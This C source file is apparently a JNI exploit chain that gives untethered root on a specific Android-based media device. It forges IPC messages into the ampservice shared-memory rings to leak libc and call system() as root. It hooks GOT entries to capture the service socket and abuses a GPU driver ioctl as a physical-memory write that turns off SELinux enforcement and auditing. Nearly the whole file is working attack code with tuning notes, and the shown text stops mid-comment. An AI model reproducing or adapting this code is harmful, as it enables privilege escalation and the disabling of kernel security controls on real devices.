#include <stdarg.h>
#include <stdint.h>
#include <sys/ioctl.h>
#include <sys/prctl.h>
#include <sys/wait.h>
#include <time.h>
/* fire.c — JNI port of rcmd-lite ampservice RCE for untethered boot-root.
 *
 * Runs inside the untrusted_app domain (all required perms are covered by
 * the `domain` attribute: /dev/ion, /dev/amp/shm file class, TCP connect,
 * ampservice unix_dgram sendto, gfx_device ioctl).
 *
 * Instead of LD_PRELOAD/dbhook we patch libampclient's GOT entries for
 * sendto/sendmsg/send in-process to capture the ampservice wake socket.
 *
 * Chain: QueryInfo leaks libc -> splat hijacks the GetSTC frame ->
 * system(cmd) inside ampservice (uid0). The command is
 * `sh /dev/amp/shm_dbg` (only /system/bin/sh resolves pre-permissive —
 * toolbox applets are SELinux-denied); it runs the pure-sh daemon staged
 * in shm_dbg (the separate 16MB debug carveout), which polls the command
 * mailbox at shm@0 and writes output to /dev/amp/o.
 *
 * CRITICAL LAYOUT FACT (proven 27nov by pre-injection shm dump):
 * /dev/amp/shm is the SERVER allocator arena. Its block table sits at
 * file offset 0x60+ with bad2dead/deadXXXX entry stamps. Any write into
 * the table corrupts it -> SIGBUS in MV_OSAL_SHM_Allocate the moment the
 * video pipeline allocates — the root cause of every crash on TV-on or
 * playback. All our writes must stay below 0x60 or in free tail pages.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <dlfcn.h>
#include <unistd.h>
#include <stdlib.h>
#include <sys/socket.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <signal.h>
#include <sys/syscall.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <jni.h>
#include <elf.h>
#include <link.h>
#include <dirent.h>
#include <sys/un.h>

typedef int (*f0)(void);typedef int (*f3)(int,void*,void*);
static unsigned *rx,*tx,rx_sva,tx_sva;static unsigned rx_sz=0x1400;
static int dbfd=-1;static unsigned char dbsa[120];static int dbsalen;

static int shm_write_at(const void*buf,int n,unsigned off);
static char logbuf[8192];static int logn;
static char flog[160]; /* persistent log — survives a kernel panic */
static void lg(const char*fmt,...){
    va_list ap;va_start(ap,fmt);
    int n=vsnprintf(logbuf+logn,sizeof(logbuf)-logn,fmt,ap);
    va_end(ap);
    if(n>0){logn+=n;if(logn>=(int)sizeof(logbuf))logn=sizeof(logbuf)-1;}
    /* shm mirror is OPT-IN: writing 8K at shm@0x20000 on every log line is
     * the ONLY shm write that happens during the settle window (before any
     * injection) — if 0x20000 falls inside ampservice's SHM allocator heap
     * it corrupts live heap metadata (bad2dead/dead001e -> SIGBUS in
     * SHM_Allocate, ampservice crash at boot+~60s, observed 27nov). flog
     * already persists the same data without touching shm. */
    if(access("/data/data/x.y/files/shmlog",F_OK)==0)
        shm_write_at(logbuf,logn+1,0x20000);
    if(flog[0]){
        int f=open(flog,O_WRONLY|O_CREAT,0644);
        if(f>=0){write(f,logbuf,logn);ftruncate(f,logn);close(f);}
    }
}

static void park(int s){
    int t=syscall(SYS_gettid);char cn[64]={0},d[64];
    snprintf(d,64,"/proc/self/task/%d/comm",t);
    FILE*c=fopen(d,"r");if(c){fgets(cn,63,c);fclose(c);}
    if(strstr(cn,"MVCC")||strstr(cn,"Reply")||strstr(cn,"msgq")||strstr(cn,"ICC"))
        for(;;)pause();
    signal(s,SIG_DFL);raise(s);
}
static void find_bufs(){
    FILE*m=fopen("/proc/self/maps","r");char l[256];
    while(fgets(l,255,m)){unsigned a,b;char nm[160]={0};
        sscanf(l,"%x-%x %*s %*s %*s %*s %159s",&a,&b,nm);
        if(strstr(nm,"dmabuf")&&b-a>=0x1000&&b-a<=0x20000){
            unsigned*p=(void*)a;
            if(p[10]==0x40){
                unsigned char*b2=(unsigned char*)p+0x40;
                if(*(unsigned*)b2==0x504f4947&&b2[7]==0){tx=p;tx_sva=p[4];}
                else if(*(unsigned*)b2==0x504f4947&&b2[7]==1){rx=p;rx_sva=p[4];rx_sz=b-a-0x40;}
            }}}
    fclose(m);
}
static int craft(unsigned char*out,unsigned rid,const unsigned char*tgt,int tlen,const char*op,const unsigned char*args,int alen){
    unsigned char*p=out;
    memcpy(p,"GIOP\x01\x00\x01\x00",8);p+=8;
    p+=4;*(unsigned*)p=0;p+=4;
    *(unsigned*)p=rid;p+=4;
    *(unsigned*)p=1;p+=4;
    *(unsigned*)p=tlen;p+=4;
    memcpy(p,tgt,tlen);p+=tlen;
    while(((p-out)&3))p++;
    int opl=strlen(op)+1;*(unsigned*)p=opl;p+=4;
    memcpy(p,op,opl);p+=opl;
    while(((p-out)&3))p++;
    if(alen){memcpy(p,args,alen);p+=alen;while(((p-out)&3))p++;}
    *(unsigned*)(out+8)=(p-out)-12;
    return p-out;
}
static int minject(unsigned char*giop,int gn){
    unsigned char*b=(unsigned char*)tx+0x40;
    unsigned wr=tx[12];
    memcpy(b+wr,giop,gn);
    __sync_synchronize();
    tx[12]=wr+gn;
    unsigned char z[12]={0};
    int r=sendto(dbfd,z,12,0,(struct sockaddr*)dbsa,dbsalen);
    if(r<0)lg("sendto: %s\n",strerror(errno));
    return r;
}
static int probe_reply(unsigned rid,int maxms,unsigned char**body){
    unsigned char*b=(unsigned char*)rx+0x40;
    for(int t=0;t<maxms;t++){
        int lim=(int)rx[12];if(lim<0||lim>(int)rx_sz-0x40)lim=(int)rx_sz-0x40;
        for(int off=0;off<lim;off++)
            if(*(unsigned*)(b+off)==0x504f4947&&b[off+7]==1
               &&*(unsigned*)(b+off+16)==rid){
                unsigned sz=*(unsigned*)(b+off+8);
                if(sz>0x200)continue;
                if(body)*body=b+off;
                if(memmem(b+off,12+sz,"NO_IMPLEMENT",12))return 2;
                if(memmem(b+off,12+sz,"BAD_PARAM",9))return 3;
                return 1;}
        usleep(2000);
    }
    return 0;
}
static unsigned char req[2048],z4[16]={0};
static unsigned char prb[256];
static int probe_drift_off(unsigned aim_off,unsigned mkrid){
    unsigned char az8[8]={0};
    int L=craft(prb,mkrid,"factory",7,"Ping",az8,8);
    tx[11]=tx[12];__sync_synchronize();
    unsigned w0=rx[12];usleep(3000);
    if(rx[12]!=w0)return -999;
    unsigned wr=rx[12];
    rx[10]=aim_off-0x10-wr;
    __sync_synchronize();
    unsigned char*tb=(unsigned char*)tx+0x40;
    unsigned twr=tx[12];
    memcpy(tb+twr,prb,L);__sync_synchronize();tx[12]=twr+L;
    unsigned char z[12]={0};
    sendto(dbfd,z,12,0,(struct sockaddr*)dbsa,dbsalen);
    for(int i=0;i<4000&&rx[12]==wr;i++)usleep(50);
    rx[10]=0x40;__sync_synchronize();
    unsigned char*b=(unsigned char*)rx+0x40;
    for(unsigned off=0;off<(unsigned)rx_sz-0x50;off+=4)
        if(*(unsigned*)(b+off)==mkrid)
            return (int)(off+0x10-(aim_off));
    return -998;
}
static int nsplat=0;
/* the forged GetSTC carries absolute R computed on the ring write pos —
 * if ampservice processes a real message in between, wr shifts and the
 * gadget jumps nowhere -> ampservice SIGBUS -> critical reboot. Wait for
 * both rings to stay idle before firing. */
static int ring_quiet(int maxms){
    for(int t=0;t<maxms;t+=20){
        unsigned a=tx[12],b=rx[12]; usleep(20000);
        if(tx[12]==a&&rx[12]==b)return 1;
    }
    return 0;
}
static int pwrite_rec(unsigned T,unsigned char*rec,int len){
    lg("PWR T=%x\n",T);
    tx[11]=tx[12];__sync_synchronize();
    unsigned w0=rx[12];usleep(2000);
    if(rx[12]!=w0){lg("busy\n");return -1;}
    unsigned wr=rx[12];
    rx[10]=T-0x10-rx_sva-wr;
    __sync_synchronize();
    unsigned char*tb=(unsigned char*)tx+0x40;
    unsigned twr=tx[12];
    memcpy(tb+twr,rec,len);__sync_synchronize();tx[12]=twr+len;
    unsigned char z[12]={0};
    sendto(dbfd,z,12,0,(struct sockaddr*)dbsa,dbsalen);
    for(int i=0;i<4000&&rx[12]==wr;i++)usleep(50);
    rx[10]=0x40;__sync_synchronize();tx[11]=tx[12];nsplat++;
    {
        unsigned rid=*(unsigned*)(rec+0x24);
        unsigned char*b=(unsigned char*)rx+0x40;
        int hit=-1;
        for(int off=0;off<(int)rx_sz-0x50;off+=4)
            if(*(unsigned*)(b+off)==rid){hit=off;break;}
        lg("splat T=%x land=%s\n",T,hit<0?"outside-ring":({static char s[32];snprintf(s,32,"rx+%x",hit+0x40);s;}));
    }
    return 0;
}

/* ---- in-process socket capture: patch libampclient GOT (BIND_NOW+RELRO
 *  -> mprotect the relro region first) --------------------------------- */
static void cap(int,const void*,int);
static ssize_t(*rsendto)(int,const void*,size_t,int,const struct sockaddr*,socklen_t);
static ssize_t(*rsendmsg)(int,const struct msghdr*,int);
static ssize_t(*rsend)(int,const void*,size_t,int);
static int(*rconnect)(int,const struct sockaddr*,socklen_t);
int connect(int fd,const struct sockaddr*sa,socklen_t sl){
    if(!rconnect)rconnect=dlsym(RTLD_NEXT,"connect");
    if(sa&&sl>=2)cap(fd,sa,sl);
    return rconnect(fd,sa,sl);
}
static void cap(int fd,const void*sa,int sal){
    if(!sa||sal<2||sal>(int)sizeof(dbsa))return;
    dbfd=fd;dbsalen=sal;memcpy(dbsa,sa,sal);
}
/* libampclient's MVCC_Reply thread asserts on our splat records in the rx
 * ring ("Message data size don't match") -> __assert2 -> abort kills the
 * whole app process. Hook __assert2 in every GOT: park the asserting
 * thread instead — we read the rx ring manually, it isn't needed. */
static void assert_park(const char*f,int l,const char*fn,const char*e){
    lg("ASSERT parked %s:%d %s: %s\n",f?f:"?",l,fn?fn:"?",e?e:"");
    for(;;)pause();
}
ssize_t sendto(int fd,const void*b,size_t n,int f,const struct sockaddr*sa,socklen_t sl){
    if(!rsendto)rsendto=dlsym(RTLD_NEXT,"sendto");
    if(n<=16&&sa)cap(fd,sa,sl);
    return rsendto(fd,b,n,f,sa,sl);
}
ssize_t sendmsg(int fd,const struct msghdr*m,int f){
    if(!rsendmsg)rsendmsg=dlsym(RTLD_NEXT,"sendmsg");
    if(m&&m->msg_name&&m->msg_iovlen&&m->msg_iov[0].iov_len<=16)
        cap(fd,m->msg_name,m->msg_namelen);
    return rsendmsg(fd,m,f);
}
ssize_t send(int fd,const void*b,size_t n,int f){
    if(!rsend)rsend=dlsym(RTLD_NEXT,"send");
    if(n<=16){struct sockaddr_storage ss;socklen_t sl=sizeof ss;
        if(getpeername(fd,(struct sockaddr*)&ss,&sl)==0)cap(fd,&ss,sl);}
    return rsend(fd,b,n,f);
}

static int patch_obj(Elf32_Addr base,const Elf32_Phdr*ph,int phnum){
    Elf32_Dyn*dyn=0;
    Elf32_Addr relro=0,relrosz=0;
    for(int i=0;i<phnum;i++){
        if(ph[i].p_type==PT_DYNAMIC)dyn=(Elf32_Dyn*)(base+ph[i].p_vaddr);
        else if(ph[i].p_type==PT_GNU_RELRO){relro=base+ph[i].p_vaddr;relrosz=ph[i].p_memsz;}
    }
    if(!dyn)return -1;
    Elf32_Addr jmprel=0;unsigned pltrelsz=0;
    Elf32_Sym*symt=0;const char*strt=0;
    for(;dyn->d_tag!=DT_NULL;dyn++){
        switch(dyn->d_tag){
            case DT_JMPREL:jmprel=base+dyn->d_un.d_ptr;break;
            case DT_PLTRELSZ:pltrelsz=dyn->d_un.d_val;break;
            case DT_SYMTAB:symt=(Elf32_Sym*)(base+dyn->d_un.d_ptr);break;
            case DT_STRTAB:strt=(const char*)(base+dyn->d_un.d_ptr);break;
        }
    }
    if(!jmprel||!symt||!strt)return -2;
    int patched=0;
    if(relro)mprotect((void*)(relro&~4095),((relro+relrosz)-(relro&~4095)+4095)&~4095,PROT_READ|PROT_WRITE);
    Elf32_Rel*r=(Elf32_Rel*)jmprel;
    for(unsigned i=0;i<pltrelsz/sizeof(Elf32_Rel);i++){
        unsigned si=ELF32_R_SYM(r[i].r_info);
        if(ELF32_R_TYPE(r[i].r_info)!=R_ARM_JUMP_SLOT||!si)continue;
        const char*nm=strt+symt[si].st_name;
        Elf32_Addr*g=(Elf32_Addr*)(base+r[i].r_offset);
        if(!strcmp(nm,"sendto")){if(!rsendto)rsendto=(void*)*g;*g=(Elf32_Addr)sendto;patched++;}
        else if(!strcmp(nm,"sendmsg")){if(!rsendmsg)rsendmsg=(void*)*g;*g=(Elf32_Addr)sendmsg;patched++;}
        else if(!strcmp(nm,"send")){if(!rsend)rsend=(void*)*g;*g=(Elf32_Addr)send;patched++;}
        else if(!strcmp(nm,"connect")){if(!rconnect)rconnect=(void*)*g;*g=(Elf32_Addr)connect;patched++;}
        else if(!strcmp(nm,"__assert2")){*g=(Elf32_Addr)assert_park;patched++;}
        else if(!strcmp(nm,"abort")){*g=(Elf32_Addr)assert_park;patched++;}
    }
    return patched;
}
static int ph_cb(struct dl_phdr_info*in,size_t sz,void*d){
    (void)sz;
    int r=patch_obj(in->dlpi_addr,in->dlpi_phdr,in->dlpi_phnum);
    if(r>0)*(int*)d+=r;
    return 0;
}
/* patch send-family GOT slots in EVERY loaded object — the doorbell is sent
 * by libOSAL (or a lazily-loaded transport lib), not necessarily libampclient */
static int patch_all(void){int p=0;dl_iterate_phdr(ph_cb,&p);return p;}
/* last-resort doorbell discovery: the client's unix dgram socket lives in
 * our own process — find a connected SOCK_DGRAM unix fd and steal peer+fd */
static void find_db(void){
    if(dbfd>=0)return;
    DIR*d=opendir("/proc/self/fd");if(!d)return;
    struct dirent*e;char lnk[64],pa[64];
    while((e=readdir(d))){
        if(e->d_name[0]=='.')continue;
        snprintf(pa,64,"/proc/self/fd/%s",e->d_name);
        int n=readlink(pa,lnk,63);if(n<0)continue;lnk[n]=0;
        if(strncmp(lnk,"socket:",7))continue;
        int fd=atoi(e->d_name),ty;socklen_t tl=4;
        if(getsockopt(fd,SOL_SOCKET,SO_TYPE,&ty,&tl)||ty!=SOCK_DGRAM)continue;
        struct sockaddr_storage ss;socklen_t sl=sizeof ss;
        if(getpeername(fd,(void*)&ss,&sl)==0&&sl>2){cap(fd,&ss,sl);break;}
        sl=sizeof ss;
        if(getsockname(fd,(void*)&ss,&sl)==0&&sl>4){
            struct sockaddr_un*su=(void*)&ss;
            if(su->sun_family==AF_UNIX&&su->sun_path[0]==0&&su->sun_path[1]=='8'){
                lg("fdbind fd=%d name=%.16s\n",fd,su->sun_path+1);
            }
        }
    }
    closedir(d);
}

/* write `buf` to /dev/amp/shm at absolute offset `off` */
static int shm_write_at(const void*buf,int n,unsigned off){
    int h=open("/dev/amp/shm",O_WRONLY);
    if(h<0)return -1;
    int r=pwrite(h,buf,n,off);
    close(h);
    return r;
}
/* fire log mirrored at shm@0x20000 only when files/shmlog exists — same
 * heap-corruption risk as lg()'s per-line mirror (see lg). */
static void flush_log_shm(void){
    if(access("/data/data/x.y/files/shmlog",F_OK)==0)
        shm_write_at(logbuf,logn+1,0x20000);
}

/* ==================== v2 plant: selinux_enforcing=0 via gal3d WRITE_DATA =
 * Ported from exploits/26-tethered-root/credr.c — the wdat() gal3d physmem
 * write primitive and the thrash() cache-eviction protocol.
 * The ampservice-domain daemon is already uid=0 with full DAC caps; only
 * SELinux blocks exec. Writing selinux_enforcing=0 flips the kernel to
 * permissive -> the daemon execs everything (toybox, setsid, real shells).
 * No child, no cred patch, no ftrace, no sid scan: one fixed write.
 *
 * selinux_enforcing VA ffffff8008eb8444, phys 0x80eb8444 — extracted with
 * vmlinux-to-elf from the kernel image dumped off THIS device
 * (kva2phys: kernel image VA -> (va & 0xffffffff) + 0x78000000).
 * WRITE_DATA goes through ioremap (non-cacheable): thrash caches around
 * each write so the kernel's next read sees memory, not a stale line. */
#define I_GCHAL 0x7530
typedef struct { uint64_t in,in_sz,out,out_sz; } DR;
typedef struct {
    uint32_t command,hw,core,status; uint64_t handle;
    uint32_t pid,engine,ignore,pad;
    union { struct { uint64_t queue; } Event; uint8_t raw[0x150]; } u;
} IF;
typedef struct { uint64_t next; uint8_t iface[0x190]; } QUEUE;
static int gfd=-1; static QUEUE*gq;
static int wdat(uint32_t phys,uint32_t val);
static void thrash(void);
static void*hb_thread(void*a){
    (void)a;
    for(;;){
        char b[40];int u=open("/proc/uptime",O_RDONLY);
        int n=u>=0?read(u,b,39):-1;if(u>=0)close(u);
        if(n>0){b[n]=0;lg("HB %s",b);}
        sleep(10);
    }
    return 0;
}
static int gal_open(void){
    int d=open("/dev/graphics/gal3d",O_RDWR); if(d<0)d=open("/dev/gal3d",O_RDWR);
    return d;
}
/* _text_phys oracle: init_uts_ns sits at _text+0xcf7738 in the dumped
 * vmlinux (exact for this build); its .name fields back /proc/sys/kernel/*.
 * Write 'XPWN' at candidate phys, watch a sysctl change -> _text_phys. */
#define OFF_UTS_REAL 0xcf7738u
#define OFF_ENF_REAL 0xe38444u
static int rd_or(const char*f,char*b,int n){
    int d=open(f,O_RDONLY); if(d<0){b[0]=0;return -1;}
    int r=read(d,b,n-1); close(d); if(r<=0){b[0]=0;return -1;}
    b[r-1]=0; return r;
}
/* uname() oracle — reads init_uts_ns.name fields directly, no proc_sys
 * needed: nodename sits at init_uts_ns+0x41 (sysname[65], nodename[65]).
 * Write 'XPWN' at candidate phys -> hostname changes -> _text_phys. */
#include <sys/utsname.h>
static int uts_scan(unsigned lo,unsigned hi){
    struct utsname u0,u;
    if(uname(&u0)){lg("uname fail\n");return -1;}
    lg("uts base host=%.40s\n",u0.nodename);
    for(unsigned P=lo;P<hi;P+=0x80000){
        unsigned a=P+OFF_UTS_REAL+0x45;      /* nodename+4 */
        thrash(); int st=wdat(a,0x4e575058); thrash(); usleep(3000);
        memset(&u,0,sizeof u); uname(&u);
        int ch=strcmp(u.nodename,u0.nodename);
        lg("uts P=%08x st=%d ch=%d host=%.40s\n",a,st,ch!=0,u.nodename);
        if(ch){ lg("UTS HIT text_phys=%08x selinux=%08x\n",
                                 P,P+OFF_ENF_REAL);
                              return P; }
    }
    return 0;
}
#define SELINUX_ENF_PHYS 0x226B8444u   /* _text_phys 0x21880000 + 0xe38444 */
#define AUDIT_ENF_PHYS   0x226A645Cu   /* audit_enabled: _text_phys + 0xe2645c —
                                        * without this, permissive floods the
                                        * kernel with avc audit records (~20k/s
                                        * lost) — hard-hang after ~6-10min */
static int wdat(uint32_t phys,uint32_t val){
    memset(gq,0,sizeof*gq);
    IF*e=(IF*)gq->iface; e->command=18;
    *(uint32_t*)(e->u.raw+0)=phys; *(uint32_t*)(e->u.raw+4)=val;
    IF t; memset(&t,0,sizeof t); t.command=15; t.u.Event.queue=(uint64_t)(uintptr_t)gq;
    DR a={(uint64_t)(uintptr_t)&t,0x190,(uint64_t)(uintptr_t)&t,0x190};
    int r=ioctl(gfd,I_GCHAL,&a);
    return r<0?-1:(int)t.status;
}
static void thrash(void){          /* evict caches: touch ~16MB fresh pages */
    static char*m; if(!m)m=malloc(16<<20);
    if(m)for(long i=0;i<(16<<20);i+=4096)m[i]++;
}
/* keeper: rewrite enforcing+audit every 10s for 10min — the writes land
 * in DRAM instantly but the kernel-visible cached copies evict at random
 * times; repeating makes the flip reliable instead of dice-rolled. */
static int enforce_rd(void){
    int e=open("/sys/fs/selinux/enforce",O_RDONLY);
    char v='?'; if(e>=0){ if(read(e,&v,1)!=1)v='?'; close(e); }
    return v;
}
static void*keeper_thread(void*arg){
    (void)arg;
    for(int i=0;i<60;i++){
        sleep(10);
        if(i%3==0)thrash();
        wdat(SELINUX_ENF_PHYS,0);
        wdat(AUDIT_ENF_PHYS,0);
    }
    lg("KEEPER done 10min\n");
    return 0;
}

/* ---------- mailbox: fire a builtins command at the ampservice daemon --
 * one atomic pwrite of "!cmd\n" at shm@0; daemon evals and appends
 * output + END to /dev/amp/o. Returns after END or timeout.
 * HARD LIMIT: the write must stay below 0x60 — shm@0x60+ is the server
 * allocator's block table, overwriting it SIGBUSes the box. */
static int mb_cmd(const char*cmd,int waitms){
    long o0=0;
    { struct stat st; if(stat("/dev/amp/o",&st)==0)o0=st.st_size; }
    char line[1024]; int n=snprintf(line,sizeof line,"!%s\n",cmd);
    if(n>0x50)return -3;
    if(shm_write_at(line,n,0)<0)return -1;
    for(int t=0;t<waitms;t+=50){
        struct stat st;
        if(stat("/dev/amp/o",&st)==0&&st.st_size>o0){
            int h=open("/dev/amp/o",O_RDONLY);
            if(h>=0){ char buf[256]={0};
                pread(h,buf,255,o0); close(h);
                if(strstr(buf,"END"))return 0; }
        }
        usleep(50000);
    }
    return -2;
}

/* ---------- plant stage: run once the ampservice daemon is alive ------ */
static int enforce_now(void){
    int e=open("/sys/fs/selinux/enforce",O_RDONLY);
    char v='?'; if(e>=0){ if(read(e,&v,1)!=1)v='?'; close(e); }
    return v;
}
static void plant_stage(void){
    gfd=gal_open();
    if(gfd<0){lg("PLANT gal3d FAIL %d\n",errno);return;}
    gq=mmap(0,0x1000,3,0x22,-1,0);
    if(gq==MAP_FAILED){lg("PLANT mmap FAIL\n");return;}
    lg("PLANT gal3d ok enf=%c\n",enforce_now());
    /* wait for the sh daemon: /dev/amp/o appears once it runs */
    for(int t=0;t<300;t++){ if(access("/dev/amp/o",F_OK)==0)break; usleep(100000); }
    if(access("/dev/amp/o",F_OK)){lg("PLANT no daemon\n");return;}
    /* telemetry loop REMOVED (27nov): the injected mailbox line used
     * `sleep`, which is NOT a builtin in the daemon sh — in enforcing the
     * enforce-read is denied AND sleep fails, so the loop spun forever
     * inside ampservice: burned a core, flooded /dev/amp/o with error
     * spam, and polluted the mailbox channel every boot. The keeper
     * thread handles the permissive flip; flog covers diagnostics. */
    pthread_t hb;
    if(pthread_create(&hb,0,hb_thread,0)==0)pthread_detach(hb);
    /* diagnostic escape hatch: files/noenf skips the write (chain-only) */
    if(access("/data/data/x.y/files/noenf",F_OK)==0){
        lg("PLANT noenf — write skipped (chain-only run)\n");return;}
    /* permissive via the fixed-address write. The ioremap write lands in
     * DRAM; the kernel keeps reading its HOT cached enforcing/audit lines
     * until a random eviction exposes the value (~1-4min observed, FLAKY —
     * audit_enabled sometimes never evicts and the avc storm (~1400/s)
     * kills the box in minutes via binder/LMK cascade). The keeper thread
     * rewrites BOTH values every 10s for 10 minutes: repetition maximizes
     * the eviction chance and covers a glitching write primitive. GPU poke
     * every 10s was never the killer — the audit storm was. */
    /* NOTE: the fifo cannot be created from this process — x.y runs as
     * an unprivileged app uid and /dev/amp is root-owned (mknod EACCES
     * regardless of SELinux mode, verified live). Creation must happen
     * in the uid0 daemon shell — see the mknod retry in the daemon. */
    for(int i=0;i<4;i++){
        thrash(); wdat(SELINUX_ENF_PHYS,0);
        wdat(AUDIT_ENF_PHYS,0); thrash();
        lg("PLANT wdat %d done\n",i);
        sleep(8);
    }
    pthread_t kp;
    if(pthread_create(&kp,0,keeper_thread,0)==0)pthread_detach(kp);
    /* NOTE: parked-daemon design is correct — verified stable 500s+ on a
     * clean system. A detach experiment (setsid copy + kill parked one ->
     * ampservice crash/restart) proved unnecessary AND dangerous: ampservice
     * is a `critical` core service whose restart cascades av_settings/
     * audioserver/cameraserver/media. Never let it die. */
    /* undo the uts-oracle marker if a scan ran this boot: nodename[0..3]
     * was stamped "XPWN" — restore "loca" (localhost) */
    thrash(); wdat(0x2257777du,0x61636f6c); thrash();
    lg("PLANT done\n");
}

JNIEXPORT jstring JNICALL Java_x_y_Fire_go(JNIEnv*env,jclass cls,jstring jlibdir,jstring jdex,int jdexsz){
    logn=0;logbuf[0]=0;
    snprintf(flog,sizeof flog,"/data/data/x.y/files/flog");
    const char*libdir=(*env)->GetStringUTFChars(env,jlibdir,0);
    const char*dexp=jdex?(*env)->GetStringUTFChars(env,jdex,0):0;
    struct sigaction sa2;memset(&sa2,0,sizeof(sa2));
    sa2.sa_handler=park;sa2.sa_flags=SA_NODEFER;
    sigaction(SIGSEGV,&sa2,0);sigaction(SIGBUS,&sa2,0);

    /* ---- isolated primitive tests (files/ flags; no chain involved) ----
     * wdtest: wdat oracle on max_threads (/proc/sys/kernel/threads-max) —
     * proves the gal3d write + phys addressing with a harmless value.
     * enfonly: the real selinux_enforcing write alone — no ampservice. */
    if(access("/data/data/x.y/files/uts",F_OK)==0){
        gfd=gal_open(); gq=mmap(0,0x1000,3,0x22,-1,0);
        lg("uts scan gfd=%d gq=%p\n",gfd,gq);
        if(gfd<0||gq==MAP_FAILED)goto out;
        /* boot.img kernel_addr = 0x01008000 — scan fine grid around the
         * load zone: bank0 low-mem [0x01000000, 0x04800000], 0x80000 grid
         * starting exactly AT kernel_addr (vendor zImage may decompress
         * to a nearby aligned base) */
        /* bank1 DRAM [0x21800000,0x7D800000] — aligned grid; the old
         * sweep falsified it with the WRONG uts offset (other build).
         * .bss+viva zone evidence => _text ~0x22-0x26M most likely */
        unsigned r=0;
        for(int n=0;n<113&&!r;n++){
            unsigned P=0x21880000+n*0x200000;
            r=uts_scan(P,P+1);
            if(r)break;
            if(access("/data/data/x.y/files/utsstop",F_OK)==0){lg("uts stop\n");break;}
        }
        lg("uts scan ret=%x\n",r);
        goto out;
    }
    if(access("/data/data/x.y/files/wdtest",F_OK)==0
       ||access("/data/data/x.y/files/enfonly",F_OK)==0){
        int enf=access("/data/data/x.y/files/enfonly",F_OK)==0;
        gfd=gal_open();
        gq=mmap(0,0x1000,3,0x22,-1,0);
        lg("isotest enf=%d gfd=%d gq=%p\n",enf,gfd,gq);
        if(gfd<0||gq==MAP_FAILED)goto out;
        if(enf){
            for(int i=0;i<4;i++){
                thrash(); int st=wdat(SELINUX_ENF_PHYS,0); thrash(); usleep(30000);
                lg("enf wdat st=%d -> enforce=%c\n",st,enforce_now());
                if(enforce_now()=='0')break;
            }
        } else {
            int h=open("/proc/sys/kernel/threads-max",O_RDONLY);
            char b[16]={0}; int n0=-1,n1=-1,n2=-1;
            if(h>=0){read(h,b,15);close(h);n0=atoi(b);}
            lg("thr0=%d\n",n0);
            if(n0>10){
                thrash(); int s1=wdat(0x80E768D8u,n0-1); thrash(); usleep(30000);
                h=open("/proc/sys/kernel/threads-max",O_RDONLY);b[0]=0;
                if(h>=0){read(h,b,15);close(h);n1=atoi(b);}
                int s2=wdat(0x80E768D8u,n0); thrash(); usleep(30000);
                h=open("/proc/sys/kernel/threads-max",O_RDONLY);b[0]=0;
                if(h>=0){read(h,b,15);close(h);n2=atoi(b);}
                lg("thr n0=%d w1(%d)=%d w2back=%d st=%d,%d\n",n0,n0-1,n1,n2,s1,s2);
            }
        }
        goto out;
    }
    /* idempotence + isolation: a live daemon means the chain already ran
     * this boot — re-running the injection corrupts ampservice a second
     * time and kills the box. Skip straight to the plant. */
    if(access("/dev/amp/o",F_OK)==0){ lg("daemon alive — plant only\n"); plant_stage(); goto out; }
    /* boot-fresh ampservice is BUSY (middleware TIM connects actively):
     * splats into live traffic corrupt it -> SIGBUS -> critical reboot.
     * Let it go idle first; files/nodelay skips the wait for tests. */
    if(access("/data/data/x.y/files/nodelay",F_OK)){
        int dly=60;
        { int f=open("/data/data/x.y/files/delay",O_RDONLY);
          if(f>=0){ char b[8]={0}; if(read(f,b,7)>0)dly=atoi(b); close(f);} }
        lg("settle %ds\n",dly);
        for(int i=0;i<dly;i++){ if(access("/dev/amp/o",F_OK)==0)break; sleep(1); }
        if(access("/dev/amp/o",F_OK)==0){ lg("daemon alive — plant only\n"); plant_stage(); goto out; }
    }

    char p[256];
    snprintf(p,sizeof p,"%s/libOSAL.so",libdir);
    void*o=dlopen(p,RTLD_NOW);
    snprintf(p,sizeof p,"%s/libampclient.so",libdir);
    void*h=dlopen(p,RTLD_NOW);
    lg("dl o=%p h=%p err=%s\n",o,h,dlerror()?: "");
    if(!o||!h){goto out;}
    int gp=patch_all();
    lg("got_patched=%d\n",gp);

    ((f0)dlsym(o,"MV_OSAL_Init"))();
    char*cfg[]={"client","iiop:1.0//127.0.0.1:999/AMP::FACTORY/factory"};
    unsigned out[32]={0};
    ((f3)dlsym(h,"AMP_Initialize"))(2,cfg,out);
    int gp2=patch_all(); /* catch lazily-loaded transport libs */
    find_db();           /* fallback: steal the client's own dgram fd */
    find_bufs();
    lg("tx_sva=%x rx_sva=%x dbfd=%d rxsz=%x gp2=%d dbsalen=%d\n",tx_sva,rx_sva,dbfd,rx_sz,gp2,dbsalen);
    if(!tx||!rx||dbfd<0)goto out;

    unsigned char a[16]={0,0,0,0,2,0,0,0,0,0,0,0,0,0,0,0};
    int rn=craft(req,0xdead3000,"factory",7,"CreateComponent",a,12);
    minject(req,rn);
    unsigned char*body=0;unsigned K=0;
    int pr0=probe_reply(0xdead3000,1500,&body);
    if(pr0==1)
        K=*(unsigned*)(body+0x0c+*(unsigned*)(body+8)-4);
    lg("K=%x pr0=%d\n",K,pr0);
    if(!K)goto out;
    unsigned PL=0;
    rn=craft(req,0xdead4000,(unsigned char*)&K,4,"QueryInfo",z4,4);
    minject(req,rn);body=0;
    int w=probe_reply(0xdead4000,8000,&body);
    lg("qi0 w=%d\n",w);
    if(w==1)PL=*(unsigned*)(body+0x20);
    for(int q=1;q<10&&!PL;q++){
        rn=craft(req,0xdead4000+q,(unsigned char*)&K,4,"QueryInfo",z4,4);
        minject(req,rn);body=0;
        if(probe_reply(0xdead4000+q,1500,&body)==1)
            PL=*(unsigned*)(body+0x20);
    }
    if(!PL){lg("LEAK FAIL\n");goto out;}
    unsigned libc=PL-0x51c2d, system=libc+0x46991;
    lg("libc=%x system=%x\n",libc,system);

    /* rootd = pure-sh daemon staged at shm_dbg@0, fired by
     * `sh /dev/amp/shm_dbg` — the ORIGINAL tethered design.
     * /dev/amp/shm IS the server allocator's arena: its block table sits
     * at file offset 0x60+ (bad2dead/deadXXXX entry stamps — verified by
     * pre-injection dump). The untethered port staged the script at
     * shm@0, overwriting the first table entries -> SIGBUS in
     * MV_OSAL_SHM_Allocate on the first video allocation (every crash on
     * TV-on/playback; idle boots stable). shm_dbg is a separate 16MB
     * debug carveout — staging there never touches the allocator.
     * The mailbox stays on shm@0: reads are free, writes are <0x60 by
